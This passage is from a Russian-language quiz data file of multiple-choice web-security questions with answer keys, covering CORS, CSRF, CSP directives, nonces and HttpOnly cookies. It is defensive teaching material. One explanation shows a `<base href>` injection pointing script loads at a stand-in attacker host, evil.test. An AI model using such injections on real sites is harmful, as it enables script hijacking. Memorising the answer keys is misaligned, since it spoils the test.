      options: [
        'Это вызывает ошибку синтаксиса DNS',
        'Злоумышленник может сгенерировать запрос с `Origin: null` из песочницы `<iframe sandbox="allow-scripts">`',
        'Браузер удаляет все cookie при Origin: null',
        'Это отключает TLS 1.3'
      ],
      correctIndex: 1,
      explanation:
        'Запросы из sandboxed iframe и локальных файлов отправляют `Origin: null`, что позволяет обойти политику SOP.',
      topicTags: ['cors', 'sop']
    },
    {
      id: 'q18_8',
      question: 'В чём суть атаки CSRF (Cross-Site Request Forgery)?',
      options: [
        'Кража базы данных через SQL-оператор UNION',
        'Принуждение браузера аутентифицированной жертвы отправить легитимный запрос на изменение состояния с её cookie',
        'Подбор пароля SSH по словарю',
        'Перехват ARP-таблицы в локальной сети'
      ],
      correctIndex: 1,
      explanation:
        'Браузер автоматически прикрепляет cookie домена к запросам, инициированным со стороннего сайта, если нет CSRF-токена или `SameSite`-ограничений.',
      topicTags: ['csrf', 'sessions']
    },
    {
      id: 'q18_9',
      question: 'Какая мера является надёжной защитой от CSRF для форм и cookie-сессий?',
      options: [
        'Проверка криптостойкого CSRF-токена на сервере в сочетании с `SameSite=Lax/Strict` и методами POST/PUT/DELETE',
        'Использование метода GET для всех действий',
        'Проверка заголовка User-Agent',
        'Скрытие формы через CSS display: none'
      ],
      correctIndex: 0,
      explanation:
        'Синхронайзер-токен (или Double Submit Cookie + кастомный заголовок) недоступен стороннему сайту благодаря SOP, а `SameSite` служит дополнительным барьером.',
      topicTags: ['csrf', 'samesite']
    },
    {
      id: 'q18_10',
      question: 'Какая директива CSP сводит на нет защиту от большинства XSS-атак?',
      options: [
        'object-src \'none\'',
        'base-uri \'none\'',
        'script-src \'unsafe-inline\'',
        'frame-ancestors \'none\''
      ],
      correctIndex: 2,
      explanation:
        '`\'unsafe-inline\'` разрешает выполнение встроенных тегов `<script>` и обработчиков событий (`onerror`, `onload`), открывая дорогу XSS.',
      topicTags: ['csp', 'xss']
    },
    {
      id: 'q18_11',
      question: 'Зачем в строгом CSP указывают директиву `base-uri \'none\'` (или `\'self\'`)?',
      options: [
        'Чтобы запретить HTML-инъекции подменять базовый URL через `<base href="...">` и перенаправлять загрузку относительных скриптов на сервер атакующего',
        'Чтобы ускорить загрузку шрифтов',
        'Чтобы скрыть версию веб-сервера Nginx',
        'Чтобы включить сжатие Brotli'
      ],
      correctIndex: 0,
      explanation:
        'Без ограничения `base-uri` тег `<base href="https://evil.test/">` заставляет браузер грузить `<script src="/app.js">` с домена злоумышленника.',
      topicTags: ['csp', 'hardening']
    },
    {
      id: 'q18_12',
      question: 'Какая директива CSP защищает страницу от встраивания в чужой `<iframe>` (Clickjacking)?',
      options: ['frame-src \'none\'', 'frame-ancestors \'none\'', 'img-src \'self\'', 'connect-src \'self\''],
      correctIndex: 1,
      explanation:
        '`frame-ancestors` управляет тем, какие сайты могут встраивать текущую страницу во фрейм, и не наследует `default-src`.',
      topicTags: ['csp', 'clickjacking']
    },
    {
      id: 'q18_13',
      question: 'Что требуется от значения `nonce` в заголовке `Content-Security-Policy: script-src \'nonce-...\'`?',
      options: [
        'Оно должно быть статической строкой из конфигурации репозитория',
        'Оно должно генерироваться криптостойким ГСЧ заново на каждый HTTP-ответ',
        'Оно должно совпадать с логином пользователя',
        'Оно должно быть короче 4 символов'
      ],
      correctIndex: 1,
      explanation:
        'Статический или предсказуемый nonce атакующий просто подставит в свой `<script nonce="...">`; nonce обязан быть одноразовым и непредсказуемым.',
      topicTags: ['csp', 'nonce']
    },
    {
      id: 'q18_14',
      question: 'Почему при XSS cookie с флагом `HttpOnly` нельзя прочитать через `document.cookie`, но аккаунт всё равно под угрозой?',
      options: [
        'Скрипт атакующего может выполнять любые действия от имени жертвы через `fetch()` прямо из её браузера, пока открыта вкладка',
        'Флаг HttpOnly отключает HTTPS',
        'HttpOnly разрешает чтение cookie через localStorage',
        'HttpOnly работает только в Firefox'
      ],
      correctIndex: 0,
      explanation:
        '`HttpOnly` мешает украсть сырое значение cookie, но XSS по-прежнему позволяет отправлять аутентифицированные запросы от имени пользователя (смена пароля, перевод средств).',
      topicTags: ['xss', 'cookies', 'httponly']
    },
    {
      id: 'q18_15',
      question: 'Для чего используется заголовок `Content-Security-Policy-Report-Only`?',
      options: [
        'Для жёсткой блокировки всех скриптов в продакшене',
        'Для безопасного тестирования новой политики CSP и сбора отчётов о нарушениях без блокировки работы сайта',
        'Для отключения политики Same-Origin Policy',
        'Для шифрования тела POST-запросов'
      ],
      correctIndex: 1,
      explanation:
        'Режим `Report-Only` фиксирует нарушения политики в консоли и отправляет отчёты на endpoint, позволяя отладить CSP перед переводом в блокирующий режим.',
      topicTags: ['csp', 'operations']
    }
  ]
};
